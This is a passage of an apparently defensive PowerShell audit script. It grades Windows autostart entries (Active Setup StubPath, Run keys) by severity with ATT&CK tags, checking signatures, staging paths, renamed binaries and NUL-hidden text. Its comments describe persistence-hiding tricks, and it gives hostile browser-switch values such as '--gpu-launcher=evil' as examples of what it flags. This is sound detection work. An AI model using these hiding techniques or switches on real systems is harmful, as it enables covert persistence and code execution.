                # The next argument is where the log goes.
                if ($i + 1 -ge $tokens.Count -or $out.Log.Length -gt 0) { $out.Ok = $false; $out.Why = $x; return $out }
                $i++
                $out.Log = [string]$tokens[$i].Text
                continue
            }
            if ($x -cmatch $script:RxGuid -or $x -cmatch $script:RxSwitchGuid) { $out.ByCode = $true; continue }
            if (-not $k.Quoted -and $x -cmatch $script:RxMsiSwitch) { continue }
            # A package or a patch. A transform (.mst) can rewrite a signed
            # package, and a PROPERTY=value is handed to the package's own
            # actions: neither is accounted for.
            if ($x -cnotmatch '^[-/]' -and (Get-AsciiFold $x) -cmatch '\.(msi|msp)\z') { $files.Add(@{ Text = $x; Dll = $false; Must = $false }); continue }
            $out.Ok = $false; $out.Why = $x; return $out
        }
        if ($files.Count -eq 0 -and -not $out.ByCode) { $out.Ok = $false; $out.Why = $(if ($tokens.Count) { 'no package' } else { 'no arguments' }); return $out }
        $out.Files = @($files.ToArray())
        return $out
    }
    $out.Ok = $false; $out.Why = 'an unknown kind of program'
    return $out
}

# PURE (the disk only through Get-FileFacts and Find-OnSearchPath). A file a
# known setup program is handed: Get-FileFacts' answer for the file Windows
# would load, or a State of 'relative' (a path this check cannot place),
# 'unplaced' (a name without a folder that is nowhere on the search path) or
# 'notlocal'. A DLL named without an extension is loaded as <name>.dll (the
# loader adds it; Microsoft documents the same default for rundll32), so that
# file is the one judged -- never a file by the bare name beside it. A name
# with no folder is looked for beside the program, in System32, then on the
# search path.
function Get-HandedFacts {
    param([string]$Text, [bool]$Dll, [string]$HostDir, [scriptblock]$Probe, [scriptblock]$DriveKind, [scriptblock]$Which, [string]$SystemRoot)
    $t = ([string]$Text).Trim(' ', "`t").Replace('/', '\')
    if ($t.Length -eq 0) { return @{ State = 'relative'; RealPath = '' } }
    if ($t -cmatch '^\\') { return @{ State = 'notlocal'; RealPath = $t } }
    $name = $t
    if ($Dll -and -not (Get-WinLeaf $t).Contains('.')) { $name = $t + '.dll' }
    $cands = New-Object System.Collections.Generic.List[string]
    $bare = $false
    if ($t -cmatch '^[A-Za-z]:\\') { $cands.Add($name) }
    elseif ($t.Contains('\')) { return @{ State = 'relative'; RealPath = $t } }
    else {
        $bare = $true
        if (-not (Test-PlainName $name)) { return @{ State = 'notlocal'; RealPath = $t } }
        if ($HostDir.Length -gt 0) { $cands.Add((Join-WinPath $HostDir $name)) }
        $cands.Add((Join-WinPath (Join-WinPath $SystemRoot 'System32') $name))
    }
    $first = $null
    foreach ($c in $cands) {
        $f = Get-FileFacts $c $Probe $DriveKind
        if ($null -eq $first) { $first = $f }
        if (-not ($f.State -eq 'absent' -or $f.State -eq 'dir')) { return $f }
    }
    if ($bare) {
        # The search path is asked only when the name is in neither place:
        # a lookup that was not needed must not report folders it skipped.
        $w = Find-OnSearchPath $name $Which
        if ($w.Length -gt 0) {
            $f = Get-FileFacts $w $Probe $DriveKind
            if (-not ($f.State -eq 'absent' -or $f.State -eq 'dir')) { return $f }
        }
    }
    # A name without a folder that is nowhere: wherever on the search path a
    # file by that name is put later, it would be loaded.
    if ($bare) { return @{ State = 'unplaced'; RealPath = $name } }
    if ($null -eq $first) { return @{ State = 'relative'; RealPath = $t } }
    return $first
}

# PURE. The folders the per-user variables in a StubPath stand for, on this
# account. A path under one of them is a different file for every user.
function Get-PerUserRoots {
    param([string]$Raw)
    $roots = New-Object System.Collections.Generic.List[string]
    foreach ($m in [regex]::Matches((Get-AsciiFold ([string]$Raw)), '%([a-z_][a-z0-9_]*)%')) {
        $name = $m.Groups[1].Value
        $src = ''
        if ((Test-Same $name 'userprofile') -or (Test-Same $name 'username')) { $src = 'USERPROFILE' }
        elseif (Test-Same $name 'appdata') { $src = 'APPDATA' }
        elseif (Test-Same $name 'localappdata') { $src = 'LOCALAPPDATA' }
        elseif (Test-Same $name 'homepath') { $src = 'HOMEPATH' }
        if ($src.Length -eq 0) { continue }
        $v = Get-AsciiFold ([string][Environment]::GetEnvironmentVariable($src))
        if ($v.Length -ge 6 -and -not (Test-InList $v @($roots.ToArray()))) { $roots.Add($v) }
    }
    return @($roots.ToArray())
}
function Test-PerUserText {
    param([string]$Text, [string[]]$Roots)
    $t = Get-AsciiFold ([string]$Text)
    foreach ($r in @($Roots)) { if ($r -and $t.Contains([string]$r)) { return $true } }
    return $false
}

# A file in this account's own AppData (Local or Roaming), where software
# installed for one user lives (Edge, OneDrive, Slack, Spotify). Only the Run
# part asks, and only for this account's own Run key: a program there in
# another account's key, or in HKLM's, is each user's copy and is named.
function Test-OwnAppData {
    param([string]$P, [string]$ProfileFolded)
    if ($ProfileFolded.Length -lt 6) { return $false }
    $q = Get-AsciiFold (Get-NormalWinPath ([string]$P))
    $base = $ProfileFolded.TrimEnd('\')
    # Where a browser or mail program saves what it was sent (Outlook's
    # attachments are under INetCache\Content.Outlook) is not where software
    # is installed: a program there was opened from a message or a page.
    foreach ($cache in @('\appdata\local\microsoft\windows\inetcache\', '\appdata\local\microsoft\windows\temporary internet files\', '\appdata\local\microsoft\olk\attachments\', '\appdata\local\temp\', '\appdata\roaming\microsoft\windows\start menu\programs\startup\')) {
        if (Test-Starts $q ($base + $cache)) { return $false }
    }
    return ((Test-Starts $q ($base + '\appdata\local\')) -or (Test-Starts $q ($base + '\appdata\roaming\')))
}

# PURE. Run only: the first argument that is not a plain switch (-x, --x-y,
# /x: no value, no word after it -- quotes around one change nothing the
# program sees), or that is a
# switch which weakens a browser or opens it to another program. '' when
# every argument is a plain switch. The owner's rule (2026-12-12): another
# vendor's program, or one of Microsoft's applications, is listed only when
# it is handed nothing but plain switches -- a value (--gpu-launcher=evil,
# --proxy-server=host) is something this check cannot account for.
function Get-NonPlainSwitch {
    param([string]$Rest)
    $t = Get-ArgTokens $Rest
    if (-not $t.Ok) { return [string]$t.Why }
    foreach ($k in @($t.Tokens)) {
        $x = [string]$k.Text
        if ($x.Length -eq 0) { return '""' }
        # Chromium's own autostart lines end in /prefetch:<digit> (a
        # prefetch slot): that exact form only.
        if ($x -cmatch '^/prefetch:[0-9]\z') { continue }
        if ($x -cnotmatch $script:RxPlainSwitch) { return $x }
        $name = [regex]::Replace((Get-AsciiFold $x), '^(?:-{1,2}|/)', '')
        if (Test-InList $name $script:RunDeniedSwitches) { return $x }
    }
    return ''
}

# PURE. A stored line cut where Windows stops reading it. A registry string
# read by a Win32 program is a C string: it ends at its first NUL, whatever
# length the value says it has, and .NET hands back the whole value (it
# drops one trailing NUL only). So `C:\Users\Public\x.exe` + NUL + `C:\Program
# Files\Vendor\tool.exe` runs x.exe while a tool that shows the value whole
# shows the second program. Returns @{ Cut; Head; Hidden }: Cut is $true when
# the text holds a NUL; Head is the text before it (what runs); Hidden is
# what follows with its NULs dropped -- '' when the value only ends in NULs
# (or NULs and characters that show as nothing), which some installers write
# and which hides nothing.
function Split-AtNul {
    param([string]$Text)
    $t = [string]$Text
    $i = Get-IndexOf $t ([string][char]0)
    if ($i -lt 0) { return @{ Cut = $false; Head = $t; Hidden = '' } }
    $h = $t.Substring($i + 1).Replace([string][char]0, '')
    # (Decided on the text as the line would show it: a control character
    # shows as a space, so a tail of them hides nothing a reader could see.)
    if ((Get-CleanText $h).Length -eq 0) { $h = '' }
    return @{ Cut = $true; Head = $t.Substring(0, $i); Hidden = $h }
}

# PURE. The line for a machine environment value that hides text after a NUL. The
# value is filled into a service's line only up to the NUL (Get-ServiceReport
# reads it that way), so the hidden text never runs; but a tool that prints
# the value whole shows it, and nothing Windows writes puts text there.
# '' when nothing is hidden. Use says what the value is used for: 'boot' for
# a Windows-folder value this audit takes from the folder Windows booted
# instead, 'conflict' for one left out because two sources disagree.
function Get-EnvNulLine {
    param([string]$Name, [string]$Where, [hashtable]$Cut, [string]$Use = '')
    if (-not ($Cut -is [hashtable]) -or -not $Cut.Cut -or ([string]$Cut.Hidden).Length -eq 0) { return '' }
    $hid = Get-CleanText ([string]$Cut.Hidden)
    $hidN = $hid.Length
    if ($hid.Length -gt 160) { $hid = $hid.Substring(0, 160) + '...' }
    $hd = Get-CleanText ([string]$Cut.Head)
    $fill = "What a service's line is filled in with: $hd"
    if ($hd.Length -eq 0) { $fill = 'Before it the value is empty' }
    if (Test-Same $Use 'boot') { $fill = "Before it: $hd (this audit takes the Windows folder from the folder Windows booted, not from this value)" }
    if (Test-Same $Use 'conflict') { $fill = "Before it: $hd (left out of the services check: another source disagrees, said above)" }
    return "[WARNING] Machine environment value '$(Get-CleanText $Name)' ($(Get-CleanText $Where)) holds a NUL character, where Windows stops reading it: the $hidN character(s) of text after it are hidden from Windows and shown by tools that print the value whole ($hid). $fill -- read the value by hand (T1543.003)."
}
# PURE. The line for a value Windows reads only up to a NUL: what it reads
# is graded in full ($G, from the caller's own grade of the head), and text
# hidden after the NUL makes it at least a WARNING that says so. A value
# that only ends in NULs is its head's grade, unchanged.
function Get-NulCutGrade {
    param([hashtable]$Cut, $G, [string]$Lf, [string]$Tech)
    if (([string]$Cut.Hidden).Length -eq 0) { return $G }
    $hid = Get-CleanText ([string]$Cut.Hidden)
    $hidN = $hid.Length
    if ($hid.Length -gt 160) { $hid = $hid.Substring(0, 160) + '...' }
    $say = "holds a NUL character, where Windows stops reading it: the $hidN character(s) of text after it are hidden from Windows and shown by tools that print the value whole ($hid)"
    if (-not ($G -is [hashtable])) {
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $Lf $say, and before it Windows reads nothing -- read it by hand $Tech." }
    }
    $ms = Get-MaxSev 'WARNING' ([string]$G.Sev)
    return @{ Sev = $ms; Tier = 'raised'; File = [string]$G.File; Line = ("[$ms] $Lf $say. What Windows reads: " + ([string]$G.Line -creplace '^\[[A-Z]+\] ', '')) }
}

# PURE. One Active Setup command, graded as if it were switched on. Returns
# @{ Sev; Tier; Line; File } -- Tier is known | listed | raised; File is the
# program when it is a local file that exists (for the "when:" line). Every
# WARNING and CRITICAL line begins "Active Setup '<component>' StubPath",
# "... runs" or "... names": tests\assert_printed_findings_raised.ps1 and
# tools\top_findings.ps1 match on that.
function Get-StubGrade {
    param([string]$Component, [string]$Stub, [scriptblock]$Probe, [scriptblock]$DriveKind, [scriptblock]$Which,
          [string]$SystemRoot = $env:SystemRoot, [string]$SystemDrive = '', [string]$Shown = '', [int]$Depth = 0, [hashtable]$Source = $null)
    if ($SystemDrive.Length -eq 0) { $SystemDrive = $SystemRoot.Substring(0, 2) }
    # Active Setup's words unless a source descriptor gives others (the Run
    # part passes one, from Get-RunReport): the same judgement, its own words.
    $label = "Active Setup '$Component'"
    $lf = $label + ' StubPath'
    $tail = "at every user's next sign-in"
    $tech = '(T1547.014)'
    $none = 'no setup command'; $use = 'Active Setup use'; $onRecord = 'Windows, Edge or Chrome'
    $argOnly = $true; $srcKnown = @(); $perUserOk = $false; $msListed = $false; $ownProfile = ''; $ownTable = $true; $switchesOnly = $false; $winListed = $false; $winAsked = $false
    if ($null -ne $Source) {
        $label = [string]$Source.Label; $lf = $label; $tail = [string]$Source.Tail; $tech = [string]$Source.Tech
        $none = [string]$Source.None; $use = [string]$Source.Use; $onRecord = [string]$Source.OnRecord
        $argOnly = $false; $srcKnown = @($Source.Known); $perUserOk = [bool]$Source.PerUserOk; $msListed = [bool]$Source.MsListed
        $ownProfile = Get-AsciiFold ([string]$Source.ProfileRoot)
        # A source with its own table: Active Setup's lines (ie4uinit,
        # IEHardenUser, Edge's setup) clear nothing there, and its plain
        # switches are the only arguments that list a line.
        $ownTable = $false; $switchesOnly = [bool]$Source.SwitchesOnly; $winListed = [bool]$Source.WinListed -and [bool]$Source.SearchPathSafe
        $winAsked = [bool]$Source.WinListed -and -not [bool]$Source.SearchPathSafe
    }
    # The raw text decides what runs (a doubled space in a folder name is
    # part of the name); the cleaned form is only for display.
    $raw = ([string]$Stub).Trim(' ', "`t", "`r", "`n")
    # Windows reads the line only up to its first NUL: grade that part, in
    # full, and say what is hidden after it.
    $cut = Split-AtNul $raw
    if ($cut.Cut) {
        $hd = ([string]$cut.Head).Trim(' ', "`t", "`r", "`n")
        $g = $null
        if ($hd.Length -gt 0) { $g = Get-StubGrade -Component $Component -Stub $hd -Probe $Probe -DriveKind $DriveKind -Which $Which -SystemRoot $SystemRoot -SystemDrive $SystemDrive -Shown (Get-CleanText $hd) -Depth $Depth -Source $Source }
        if (([string]$cut.Hidden).Length -eq 0 -and $hd.Length -eq 0) { return @{ Sev = 'OK'; Tier = 'listed'; File = ''; Line = "[INFO] $lf holds only NUL characters: Windows reads it as empty, so it runs nothing." } }
        return (Get-NulCutGrade -Cut $cut -G $g -Lf $lf -Tech $tech)
    }
    $s = $Shown
    if ($s.Length -eq 0) { $s = Get-CleanText $raw }
    if ($raw.Length -gt $script:MaxStubLength) {
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $lf is $($raw.Length) characters long -- not parsed; $none needs that. It begins: $($s.Substring(0, [Math]::Min(120, $s.Length))) $tech." }
    }
    # A caller that has already filled the line in from the variables
    # Windows will use (the machine's, for a service) says so: what is left
    # must not be filled in from THIS process's environment, where the
    # auditing account's variables override the machine's.
    $x = $raw
    if (-not [bool]$Source.FilledIn) { $x = Expand-StubText $raw }
    if ($x.Length -gt $script:MaxStubLength) {
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $lf grows to $($x.Length) characters once its %variables% are filled in -- not parsed; $none needs that. It begins: $($s.Substring(0, [Math]::Min(120, $s.Length))) $tech." }
    }
    if ($x -cmatch '[\x00-\x08\x0A-\x1F\x7F]') {
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $lf holds a line break or another control character, which $none does -- not parsed: $s $tech." }
    }
    $xf = Get-AsciiFold $x
    $pu = @(Get-PerUserRoots $raw)
    # Windows' own two argument-only entries, by exact text: nothing runs
    # unless a file by that name is where Windows would look.
    if ($argOnly -and $Depth -eq 0 -and (Test-InList $raw $script:StockArgOnly)) {
        $where = ''; $g = $null
        if (Test-Starts $raw '/') {
            $where = $SystemDrive.TrimEnd('\') + '\' + $raw.TrimStart('/') + '.exe'
            $g = Get-FileFacts $where $Probe $DriveKind
        } else {
            $where = $raw + '.exe'
            $w = Find-OnSearchPath $where $Which
            if ($w.Length -gt 0) { $g = Get-FileFacts $w $Probe $DriveKind }
        }
        if ($null -ne $g -and (Test-Present $g)) {
            return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $lf names no program, only arguments ($s), and Windows would find $(Get-CleanText ([string]$g.RealPath)) for it: that file runs $tail -- read what it is $tech." }
        }
        return @{ Sev = 'OK'; Tier = 'listed'; File = ''; Line = "[INFO] $lf names no program, only arguments ($s) -- nothing by that name was found where this audit could look from this account (no $where). This exact text is Windows' own entry; another account's own PATH folders are not visible from here." }
    }
    foreach ($rx in $script:ToolContent) {
        if ($xf -cmatch $rx) { return @{ Sev = 'CRITICAL'; Tier = 'raised'; File = ''; Line = "[CRITICAL] $lf carries attack-shaped command content ($rx) and runs ${tail}: $s $tech" } }
    }
    if ($xf -cmatch '(?<![a-z0-9_])(powershell|pwsh)(?![a-z0-9_])') {
        foreach ($rx in $script:PowerShellContent) {
            if ($xf -cmatch $rx) { return @{ Sev = 'CRITICAL'; Tier = 'raised'; File = ''; Line = "[CRITICAL] $lf carries attack-shaped command content ($rx) and runs ${tail}: $s $tech" } }
        }
    }
    # An address where a program belongs: CreateProcess cannot run it, but a
    # shell would open it.
    if ((Get-AsciiFold (Get-FirstToken $x)) -cmatch '^[a-z][a-z0-9+-]{1,15}:(?://|[^\\/])') {
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $lf names an address, not a program: $s -- if Windows hands it to the shell it is opened $tail $tech." }
    }
    $r = Resolve-StubProgram -Line $x -Probe $Probe -DriveKind $DriveKind -Which $Which -SystemRoot $SystemRoot -SystemDrive $SystemDrive
    $p = [string]$r.Program
    $pv = Get-CleanText $p
    $f = $r.Facts
    $cls = $null
    if ($r.Shape -eq 'found' -and $f.State -eq 'signed') { $cls = Get-ProgramClass -Path $p -Facts $f -SystemRoot $SystemRoot }
    # msiexec is told where to write its log: a destination, not something it
    # runs, so a log under %TEMP% is not "a file in a staging path".
    $acct = $null; $skip = ''
    if ($null -ne $cls -and (Test-InList ([string]$cls.Kind) @('stock-inert', 'stock-rundll', 'stock-regsvr', 'stock-msi'))) {
        $acct = Get-StockArgAccount -Kind ([string]$cls.Kind) -Rest ([string]$r.Rest) -Leaf ([string]$cls.Leaf)
        if ($acct.Ok) { $skip = [string]$acct.Log }
    }
    if (Test-StagingText $x $skip) {
        # CRITICAL whatever the program is; the resolved program only decides
        # whether the line says "runs" or "hands".
        $ft = Get-FirstToken $x
        $stg = @(@($r.Tried) | Where-Object { Test-StagingText $_ })
        # The program is a local file that exists: its times go on the "when:"
        # line, which a reader needs to place a staged program in time.
        if ($r.Shape -eq 'found' -and (Test-StagingText $p)) { return @{ Sev = 'CRITICAL'; Tier = 'raised'; File = $p; Line = "[CRITICAL] $lf runs $pv from a staging path ${tail}: $s $tech" } }
        if ($r.Shape -eq 'notfound' -and $stg.Count) { return @{ Sev = 'CRITICAL'; Tier = 'raised'; File = ''; Line = "[CRITICAL] $lf runs $(Get-CleanText ([string]$stg[0])) from a staging path $tail -- the file is not there yet: $s $tech" } }
        if (Test-StagingText $ft) { return @{ Sev = 'CRITICAL'; Tier = 'raised'; File = ''; Line = "[CRITICAL] $lf runs $(Get-CleanText $ft) from a staging path ${tail}: $s $tech" } }
        $to = Get-WinLeaf ($ft.Replace('/', '\'))
        if ($r.Shape -eq 'found') { $to = Get-AsciiFold (Get-WinLeaf $p) }
        return @{ Sev = 'CRITICAL'; Tier = 'raised'; File = ''; Line = "[CRITICAL] $lf hands a file in a staging path to $(Get-CleanText $to) ${tail}: $s $tech" }
    }
    if ($r.Shape -eq 'none') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $lf names no file this check could resolve: $s -- read it by hand $tech." } }
    if ($r.Shape -eq 'notlocal') {
        if ($null -ne $f -and $f.State -eq 'reparse') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $lf names a program whose path runs through a link or a placeholder ($(Get-CleanText ([string]$f.Link))) -- not followed and not opened by this audit; what is behind it runs ${tail}: $s $tech." } }
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $lf names a program that is not a plain file on a local fixed drive ($pv) -- not opened by this audit; it would run from there ${tail}: $s $tech." }
    }
    if ($r.Shape -eq 'relative') {
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $lf names a program by a relative path ($pv): where that lands depends on the folder Windows starts the command in, which this check cannot know: $s -- read it by hand $tech." }
    }
    if ($r.Shape -eq 'notfound') {
        $tried = @($r.Tried)
        if ($r.Bare) { return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $lf names a program without its folder ($(Get-CleanText (Get-FirstToken $x))), and this account's search path does not hold it: a file by that name on a user's search path would run ${tail}: $s $tech." } }
        $named = Get-CleanText ([string]$r.Named)
        $stg = @($tried | Where-Object { Test-StagingText $_ })
        if ($stg.Count) { return @{ Sev = 'CRITICAL'; Tier = 'raised'; File = ''; Line = "[CRITICAL] $lf runs $(Get-CleanText ([string]$stg[0])) from a staging path $tail -- the file is not there yet: $s $tech" } }
        if (([string]$r.Unsure).Length -gt 0) { return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label names $named, which is not on disk, and the line can also be read as $(Get-CleanText ([string]$r.Unsure)), which this check does not take for the program -- so it cannot say that nothing runs: $s $tech." } }
        if ($r.Truncated) { return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label names $named, which is not on disk, and the line has more words than this check reads as a path ($($script:MaxTries)), so it cannot say that nothing runs: $s $tech." } }
        $outside = @($tried | Where-Object { -not (Test-AdminOnlyPath $_ $SystemRoot) })
        if ($tried.Count -eq 0 -or $outside.Count) {
            $where = $named
            if ($outside.Count) { $where = Get-CleanText ([string]$outside[0]) }
            return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label names $where, which is not on disk, in a folder a standard user may be able to write to: a file placed there later runs $tail -- a left-behind entry, or one waiting for its file: $s $tech." }
        }
        return @{ Sev = 'OK'; Tier = 'listed'; File = ''; Line = "[INFO] $label names $named, which is not on disk -- a stale entry under a folder that by its name only an administrator can write (its permissions were not read): Windows' attempt fails and nothing runs. ($s)" }
    }
    if (Test-StagingText $p) { return @{ Sev = 'CRITICAL'; Tier = 'raised'; File = ''; Line = "[CRITICAL] $lf runs $pv from a staging path ${tail}: $s $tech" } }
    if (-not $perUserOk -and ((Test-PerUserText $p $pu) -or (Test-PerUserText (Get-FirstToken $x) $pu))) {
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf names a program inside each user's own profile ($pv on this account): what runs $tail is whatever each user has there, and this audit sees only its own account's copy: $s $tech." }
    }
    if (([string]$r.Twin).Length -gt 0) {
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf names a program without its folder, and Windows holds that name twice ($pv and $(Get-CleanText ([string]$r.Twin))): which one runs depends on the program that starts the command -- read both: $s $tech." }
    }
    $leaf = Get-AsciiFold (Get-WinLeaf $p)
    $lv = Get-CleanText $leaf
    if (Test-InList ([regex]::Match($leaf, '\.[^.]*\z').Value) $script:ScriptExt) { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf runs a script file ${tail}: $s -- read what it runs $tech." } }
    $st = [string]$f.State
    if ($st -eq 'unread') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label names $pv, whose file could not be read ($(Get-CleanText ([string]$f.Why))) -- not graded: $s $tech." } }
    if ($st -eq 'unverified') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $label runs $pv $tail, and its signature could not be verified ($(Get-CleanText ([string]$f.Why))): $s $tech." } }
    if ($st -ne 'signed') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $label runs $pv $tail, and it is not validly signed ($($f.Status)): $s $tech." } }
    $cn = Get-CleanText ([string]$f.CN)
    if ($cls.Renamed) {
        if (Test-MicrosoftSigner ([string]$f.CN)) { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf runs $pv, which is Microsoft's $(Get-CleanText ([string]$cls.Original)) under another name, ${tail}: $s -- a system program under a borrowed name is how its own name is kept out of sight $tech." } }
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf runs $pv (signed by $cn), which sits where Chrome's own installer belongs but was built as '$(Get-CleanText ([string]$cls.Original))', ${tail}: $s -- read what it is $tech." }
    }
    # The line found a program, and an earlier reading of the same line names
    # something else that may be there. CreateProcess takes the one found
    # here; how Windows starts a StubPath is not measured.
    if (([string]$r.Unsure).Length -gt 0) {
        $what = 'a path this audit may not open'
        if ($r.UnsureIsFile) { $what = 'a file that is there' }
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf runs $pv by one reading of the line, but an earlier reading of it names $what ($(Get-CleanText ([string]$r.Unsure))): which one runs $tail depends on how Windows reads the line -- read both: $s $tech." }
    }
    # Written with its full path -- drive, folders, extension -- and found at
    # its first reading: only then is there one file this line can mean.
    $plain = (($r.Quoted -or $r.At -eq 0) -and [bool]$r.Full)
    # A source's own measured table: the program at its exact place, built
    # under its own name, signed under the signer's whole name, handed exactly
    # its own arguments. A row whose file carries no built-in name cannot show
    # which program it is, so it lists the line instead of clearing it.
    foreach ($kr in $srcKnown) {
        if (-not $plain) { break }
        if (-not (Test-KnownRowPath $p ([string]$kr.Rel) $SystemRoot $SystemDrive)) { continue }
        if (-not (Test-Same ([string]$f.CN) ([string]$kr.Signer))) { continue }
        if (-not (Test-Same (Get-AsciiFold (([string]$r.Rest).Trim(' ', "`t"))) (Get-AsciiFold ([string]$kr.Args)))) { continue }
        $korig = Get-BuiltName $f
        if (([string]$kr.Orig).Length -eq 0) {
            if ($korig.Length -eq 0) { return @{ Sev = 'OK'; Tier = 'listed'; File = $p; Line = "[INFO] $label runs $pv (signed by $cn) from the place a clean Windows keeps it, but the file carries no built-in name, so which program it is cannot be shown: listed, not cleared <- $s" } }
            continue
        }
        if (Test-Same (Get-AsciiFold $korig) (Get-AsciiFold ([string]$kr.Orig))) {
            # A vendor's measured line is listed, never cleared: only
            # Windows' own lines read [OK].
            if ([bool]$kr.Listed) { return @{ Sev = 'OK'; Tier = 'listed'; File = $p; Line = "[INFO] $label runs $pv (signed by $cn), a line measured on a clean Windows for this program: listed, not cleared -- this check judged its place, signer, built name and arguments, not what it does <- $s" } }
            return @{ Sev = 'OK'; Tier = 'known'; File = $p; Line = "[OK] ${label}: $pv (signed by $cn) <- $s" }
        }
    }
    # Active Setup's stock programs (ie4uinit, rundll32, regsvr32, msiexec,
    # Edge's and Chrome's setup) are known only to Active Setup's table: from
    # a source with a table of its own they are graded like any other
    # Microsoft program, or any other vendor's.
    if (-not $ownTable -and $null -ne $cls -and (Test-Starts ([string]$cls.Kind) 'stock-')) {
        if (Test-MicrosoftSigner ([string]$f.CN)) { $cls.Kind = 'ms-other' } else { $cls.Kind = 'vendor' }
    }
    if ($cls.Kind -eq 'scripthost') {
        # `cmd /D /C start <full path>.exe ...` runs that program: grade it
        # as the whole line. Only that shape (with /D: without it cmd first
        # runs whatever its AutoRun value holds) -- Microsoft's own cmd.exe in
        # its own folder, written with its full path, a full path with its
        # .exe and nothing in it cmd splits a name on, a file that exists,
        # nothing cmd would expand or chain, and once. Any other `start` is
        # found by cmd's own rules (.COM before .EXE, file associations),
        # not these.
        if ($Depth -eq 0 -and $plain -and $cls.Sure -and (Test-Same $leaf 'cmd.exe') -and $x -cnotmatch '[&|<>^%!"()@]') {
            $rest = [string]$r.Rest
            $c = [regex]::Match((Get-AsciiFold $rest), '^[ \t]*/d[ \t]+/c[ \t]+start[ \t]+([a-z]:\\[^ \t,;=]*\.exe)((?:[ \t].*)?)\z')
            if ($c.Success) {
                # Cut from the text as written (folding keeps positions).
                $innerPath = $rest.Substring($c.Groups[1].Index, $c.Groups[1].Length)
                $innerArgs = $rest.Substring($c.Groups[2].Index, $c.Groups[2].Length)
                $inner = Get-FileFacts $innerPath $Probe $DriveKind
                if (Test-Present $inner) {
                    return (Get-StubGrade -Component $Component -Stub ($innerPath + $innerArgs) -Probe $Probe -DriveKind $DriveKind -Which $Which -SystemRoot $SystemRoot -SystemDrive $SystemDrive -Shown $s -Depth 1 -Source $Source)
                }
            }
        }
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf runs a script host ${tail}: $s -- read what it runs $tech." }
    }
    if ($cls.Kind -eq 'interpreter') {
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf runs a script host ($lv, an interpreter) ${tail}: $s -- read what it runs $tech." }
    }
    if ($cls.Kind -eq 'ms-other') {
        # A Run entry may name one of Microsoft's applications (Edge, OneDrive,
        # Teams), which are signed "Microsoft Corporation" and live outside the
        # Windows folder: handed nothing but plain switches, from an
        # administrator's folder or this account's own AppData, it is listed.
        # Windows' own programs are signed "Microsoft Windows" and belong in
        # the Windows folder: one anywhere else, or a Microsoft program
        # anywhere under the Windows folder that this check does not know, is
        # a system file moved -- the setup for loading a file placed beside it
        # -- and stays named, whatever it is handed. (Measured: the first draft
        # let System32\wbem\ie4uinit.exe, Windows\Help\unregmp2.exe and a
        # Microsoft Windows program under Program Files\Acme read [INFO].)
        $underWin = Test-Starts (Get-AsciiFold (Get-NormalWinPath $p)) ((Get-AsciiFold $SystemRoot).TrimEnd('\') + '\')
        # Built under the name it carries (a copy of PowerShell 7 or MSBuild
        # under another name is not "one of Microsoft's applications"), and
        # not one that runs what it is pointed at.
        $built = Get-BuiltName $f
        $mayList = ((Test-Same $built $leaf) -and -not (Test-InList $leaf $script:RunNotListed))
        if ($msListed -and $mayList -and (Test-Same ([string]$f.CN) 'Microsoft Corporation') -and -not $underWin -and ((Test-AdminOnlyPath $p $SystemRoot) -or ($perUserOk -and (Test-OwnAppData $p $ownProfile))) -and (Get-NonPlainSwitch ([string]$r.Rest)).Length -eq 0) {
            return @{ Sev = 'OK'; Tier = 'listed'; File = $p; Line = "[INFO] $label runs $pv (signed by $cn), one of Microsoft's applications outside the Windows folder, handed nothing but plain switches: this check judged its signature and its arguments, not what it does <- $s" }
        }
        # Where only the built-in name or the arguments kept it off the list,
        # say which, so the line can be read without this file.
        if ($msListed -and (Test-Same ([string]$f.CN) 'Microsoft Corporation') -and -not $underWin -and ((Test-AdminOnlyPath $p $SystemRoot) -or ($perUserOk -and (Test-OwnAppData $p $ownProfile))) -and -not (Test-InList $leaf $script:RunNotListed)) {
            if ($built.Length -gt 0 -and -not (Test-Same $built $leaf)) {
                return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf runs $pv (signed by $cn), which was built as '$(Get-CleanText $built)', not under the name it carries, ${tail}: $s -- a Microsoft program under another name is not listed; read what it is $tech." }
            }
            $argBad = Get-NonPlainSwitch ([string]$r.Rest)
            if ($argBad.Length -gt 0) {
                return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv (signed by $cn) something this check cannot account for ($(Get-CleanText $argBad)) ${tail}: $s -- a signature says who made a program, not what it is told to do; check that this is software you installed $tech." }
            }
        }
        # Services only (the owner's rule, 2026-12-20): until rows from a
